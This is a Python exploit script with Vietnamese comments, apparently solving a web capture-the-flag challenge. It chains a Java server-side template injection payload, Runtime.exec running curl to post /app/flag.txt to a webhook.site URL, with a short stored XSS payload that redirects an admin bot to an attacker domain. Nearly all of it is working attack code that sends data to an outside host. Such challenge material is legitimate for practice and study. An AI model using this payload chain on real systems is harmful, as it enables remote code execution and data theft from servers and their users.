import requests
import re
import sys

# ================= CẤU HÌNH =================
# Thay bằng Webhook URL của bạn
WEBHOOK_URL = "https://webhook.site/450b72a1-eb63-49d6-9588-bb0c17892fff" 

# Thay bằng domain ngắn <= 4 ký tự của bạn (VD: x.io, v.je)
SHORT_DOMAIN = "//x.io" 

WEB_URL = "http://challenge.ara-its.id:8080"
BOT_URL = "http://challenge.ara-its.id:3030/visit"
# ============================================

def exploit():
    session = requests.Session()
    
    # 1. SSTI Payload (Đọc cờ và gửi tới Webhook)
    ssti_payload = f"${{T(java.lang.Runtime).getRuntime().exec(new String[]{{'sh','-c','curl -d @/app/flag.txt {WEBHOOK_URL}'}})}}"
    
    print("[*] Đang đăng ký tài khoản với SSTI payload...")
    session.post(f"{WEB_URL}/register/save", data={
        "username": ssti_payload,
        "password": "password123"
    })
    
    print("[*] Đang đăng nhập...")
    session.post(f"{WEB_URL}/login", data={
        "username": ssti_payload,
        "password": "password123"
    })
    
    res = session.get(f"{WEB_URL}/profile")
    match = re.search(r'/user/(\d+)', res.text)
    if not match:
        print("[-] Không lấy được ID. Dừng.")
        sys.exit(1)
        
    user_id = match.group(1)
    print(f"[+] User ID của bạn: {user_id}")
    
    # 3. Payload XSS bypass 20 chars + Syntax Safe
    # Payload Render ra HTML sẽ là: console.log("...: "+open('//x.io')+""); -> Cú pháp JS hợp lệ hoàn toàn
    xss_payload = f"\"+open('{SHORT_DOMAIN}')+\""
    
    if len(xss_payload) > 20:
        print(f"[-] LỖI: Payload [{xss_payload}] dài {len(xss_payload)} ký tự! Vượt quá 20 ký tự.")
        sys.exit(1)
        
    print(f"[*] Đang chèn XSS Payload: {xss_payload} ({len(xss_payload)}/20 chars)...")
    session.post(f"{WEB_URL}/profile/update", data={
        "id": user_id,
        "username": ssti_payload, 
        "confessionsCount": xss_payload
    })
    
    # 4. Gửi User ID cho Bot Admin thăm
    print(f"[*] Đang gửi User ID [{user_id}] cho Admin Bot...")
    res = requests.post(BOT_URL, data={"userid": user_id})
    
    if "successfully" in res.text.lower():
        print("[+] Bot Admin đã truy cập trang của bạn.")
        print("[+] Bot sẽ bị XSS điều hướng mở domain ngắn của bạn, và kích hoạt form POST ẩn.")
        print(f"[*] => Kiểm tra Webhook {WEBHOOK_URL} của bạn ngay!")
    else:
        print("[-] Lỗi Bot:", res.text)

if __name__ == "__main__":
    exploit()